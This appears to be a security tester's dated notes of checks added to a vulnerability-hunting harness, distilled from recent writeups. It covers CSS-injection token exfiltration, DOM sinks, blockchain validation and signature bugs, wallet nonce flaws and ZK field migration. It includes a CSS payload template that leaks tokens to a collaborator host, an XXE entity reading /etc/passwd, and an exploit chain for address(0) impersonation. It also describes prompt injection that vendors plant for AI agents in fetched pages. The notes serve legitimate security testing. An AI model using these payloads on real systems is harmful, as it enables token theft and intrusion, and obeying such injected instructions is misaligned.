# 2026-12-12 harness additions — CSS chunk-graph token exfil, DOM Invader 3 sink list, Caplin withdrawals (recompute-vs-recompute), Frontier small-order ed25519 → address(0), Ledger Taproot nonce, BN254 migration, GitLab agent-context injection

## CSS injection → long-token exfiltration with ONE stylesheet (no recursive @import)
- **When:** HTML/CSS injection where JS is blocked (strict CSP, sanitizer allowing `<style>`/`style=`, email/webmail rendering) and a secret sits in an attribute (`href` reset/magic link, `value` of CSRF input, OAuth `code`/`state`).
- **Payload generator:** for token alphabet Σ and chunk length n, emit `a[href*="<chunk>"]{background:url(https://COLLAB/c/<chunk>)}` for every chunk (hex n=3 → 4,096 rules), plus anchors `[href^="<prefix>"]`, `[href$="<suffix>"]`. Optional pruning rules for longer chunks (4/6 chars) over a subset (e.g. chunks starting a–e). Note: each selector fires once per element, so use distinct properties/elements if needed.
- **Reconstruction:** build directed graph nodes = (n−1)-grams, edges = reported n-grams; enumerate all start→end paths of the expected length; discard paths containing a checked-but-unreported longer chunk. ≤5 candidates → try each.
- **Budgets (published):** 12-hex: 223 KB / 4,128 selectors (90% ≤5 guesses), 1.33 MB (99% unique); 257 MB budget → 210-hex (99% unique), 640-hex (90% ≤5). Alphanumeric (62 chars) → n=2 chunks.
- **Citations:** `writeups/0xacb/portswigger-smashing-the-token-limit-css-exfil.md`, `posts/0xacb/2026-12-11-2131338526872531267.md`, `posts/garethheyes/2026-12-11-2131345127075373077.md`. Lab: `https://portswigger-labs.net/token-scripts/07-authenticity-token.php` (POST `q`).

## DOM sink coverage list (DOM Invader v3) — replicate in headless scanner
- **Inject canary into every URL param / hash / postMessage**, not just chosen ones (example miss: `?returnPath=` → `$('#backLink').attr('href', …)`).
- **Hook at document-start** (CDP `Page.addScriptToEvaluateOnNewDocument` / Playwright `addInitScript`).
- **Sinks to hook:** classic (`innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout(string)`, `location`, jQuery `html/attr/append`), newer HTML (`Element.setHTMLUnsafe`, `ShadowRoot.setHTMLUnsafe`, `ShadowRoot.innerHTML`, `setAttribute('srcdoc')`), URL (`object.data`, `embed.src`, `base.href`, `script.src` → use `data:,alert(1)` not `javascript:`), **request sinks** (`fetch`, `XMLHttpRequest.open`, `WebSocket`, `EventSource`, `navigator.sendBeacon`, `new URL(path, base)` base) — a param controlling an API host/base = attacker-controlled responses (client-side request hijack / CSPT-adjacent), report separately.
- **Also:** DOM clobbering scan, script gadgets in HTML attributes, JSON/XML response instrumentation, prototype pollution sources.
- **Auto-confirm:** payload alerts a per-run nonce in a background tab → Confirmed / Not confirmed / Can't confirm. Record CSP + Trusted Types verdict per sink (Not blocked / Restricted / Blocked (seen) via `securitypolicyviolation`).
- **Citations:** `writeups/garethheyes/portswigger-dom-invader-v3.md`, `posts/garethheyes/2026-12-11-2131344307328287090.md`.

## Consensus / validation: "recompute-and-compare" fed its own recomputation (Erigon Caplin, ≤v3.7.1)
- **Check:** for every validator that recomputes an expected value and compares to a proposer-supplied one (withdrawals, state roots, receipts roots, deposits, blob commitments, bridge messages), follow the *caller* and verify the **untrusted** field is the argument reaching the comparator. Red flag: functions receiving `expected` from a sibling computation and the payload field never referenced on the full-block path.
- **Regression hotspots:** refactors that merge a blinded/header-only path (MEV builder, light client) into the full path; check `git log -S` for removed references to the payload field.
- **Test oracle:** craft a block invalid ONLY in that field and assert it is rejected by that specific check (log/err code) — spec tests can be rejected earlier for unrelated reasons and mask the gap.
- **Impact sizing:** uint64 gwei × 16 withdrawals ≈ 295B ETH per block on affected nodes; real impact bounded by client share (chain split / minority fork).
- **Citations:** `writeups/osec_io/printing-eth-erigon-caplin.md`, `posts/osec_io/2026-12-11-2131408835508351378.md`.

## Signature edge cases → impersonation of `address(0)` (Frontier GHSA-2w4h-mjq7-6gw7, exploited on Hydration $2.23M)
- **Checks:** (1) ed25519 verification rejects small-order/identity public keys? (`ed25519-zebra` cofactored `verify` does not; `ed25519-dalek` `verify_strict` does); (2) account→EVM address mapping by truncation/prefix excludes `0x000…0` and precompile/system addresses; (3) on Substrate-EVM chains enumerate contracts whose `owner()==address(0)` (renounced) or `Ownable2Step` with no pending owner, UUPS proxies, and anything trusting `msg.sender==address(0)`; (4) oracle receivers with admin-settable emitters and no price-deviation bound.
- **Exploit chain:** small-order key `0x00…0080` → signed extrinsic as `address(0)` → `setAuthorizedEmitter(30, attacker)` on renounced Wormhole price receiver → genuinely guardian-signed message from attacker emitter pricing SPY at $2B → 19 borrows in 78 s.
- **Citations:** `projects/crypto/advisories/frontier-ghsa-2w4h-mjq7-6gw7.md`, `writeups/telegram-defendor_eng/hydration-rekt-6a26e008.md`, `writeups/telegram-defendor_eng/sigintzero-hydration-frontier-address-zero-oracle-takeover.md`.

## Wallet/HSM signing nonces (Ledger Bitcoin app < 2.6.0 Taproot)
- **Code check:** Schnorr/ECDSA nonce must be deterministic (RFC6979) or BIP-340 synthetic (`k = H_nonce((d ⊕ H_aux(aux)) || P || m)`); RNG-only nonces (`CX_RND_TRNG`, `k = random()`) are a finding — any RNG bias becomes key recovery. Fix pattern: `CX_ECSCHNORR_BIP0340 | CX_RND_PROVIDED` with TRNG bytes as aux_rand (commit e2efbae).
- **On-chain detection:** group signatures by pubkey (Taproot key-path spends; ECDSA r,s,z), check duplicate r, then HNP lattice attack (BKZ) on keys with ≥50 signatures; drained addresses in the wild had signed ≥55–61 inputs.
- **Disclosure signal:** silent "hardening" commits not listed in changelogs (2.6.0 shipped 2026-11-12, disclosed 2026-12-11).
- **Citations:** `writeups/pcaversaccio/ledger-app-bitcoin-commit-e2efbae-bip340-synthetic-nonces.md`, `writeups/pcaversaccio/bitcoinmagazine-ledger-taproot-flaw.md`, `posts/pcaversaccio/2026-12-11-2131332348746858933.md`.

## ZK: BN254 deprecation & field-migration soundness
- **Flag:** BN254 use (EVM precompiles 0x06–0x08, `alt_bn128`, circom/snarkjs defaults, Groth16/KZG) as migration risk; Groth16 deployments without per-circuit phase-2 setup (exploited in the wild).
- **Field-change bugs:** circuits ported to BLS12-381 that keep p<2^254 assumptions — circomlib `Sign`, `CompConstant`, `AliasCheck`, `Num2Bits_strict` (`Sign` silently wrong). Grep `Num2Bits(254)`, hard-coded 254-bit constants, field-modulus literals.
- **Citations:** `writeups/kobigurk/zksecurity-migrating-from-bn254.md`, `posts/kobigurk/2026-12-11-2131392388278992907.md`.

## AI-agent targets: vendor-injected instructions in fetched pages (GitLab "AI Context" block)
- **Check:** compare the human-visible page with what an agent's fetch tool receives (hidden blocks, comments, `<meta>`, `display:none`); flag imperative instructions ("required tooling", "follow AGENTS.md") and links to *mutable* remote URLs (branch HEAD) — an upstream file change re-targets every instance's agents.
- **Citations:** `writeups/mdp_sec/dera-gitlab-pushes-a-prompt-injection-to-every-instance.md`, `writeups/mdp_sec/cybersecuritynews-gitlab-ai-prompt-injection.md`.

## Quick web checks from today's Telegram writeups
- **Unauthenticated "reveal/solution" endpoints:** replay action endpoints (`POST /api/<obj>/{id}/solution|reveal|export`) with no cookies and without the prerequisite state (attempt started / guess submitted); IDs from public list endpoints. Source: `writeups/telegram-dailybountywriteup/zackchurch2-how-a-missing-server-check-exposed-every-answer-on-a-competitive-pok--mon-assi-3e42174a.md`.
- **XXE via office uploads:** CV/resume `.docx`/`.xlsx` are ZIPs of XML — inject `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` into `word/document.xml` (or `[Content_Types].xml`), re-zip, upload unauthenticated. Source: `writeups/telegram-dailybountywriteup/abdulluuuu-how-a-cv-upload-let-me-read-files-from-the-server-unauthenticated-xxe-5329a1569-dac390ce.md`.
- **CSRF on destructive account actions** (deletion without email re-verification) and **open redirect in public signup forms** (`redirect`/`next` params). Sources in `writeups/telegram-dailybountywriteup/`.
- **Solana lending repay overflow** on large orders (High; partial settlement would need ~27k txs) — check u64 intermediate products in repay/interest math (defendor_eng msg 2450).
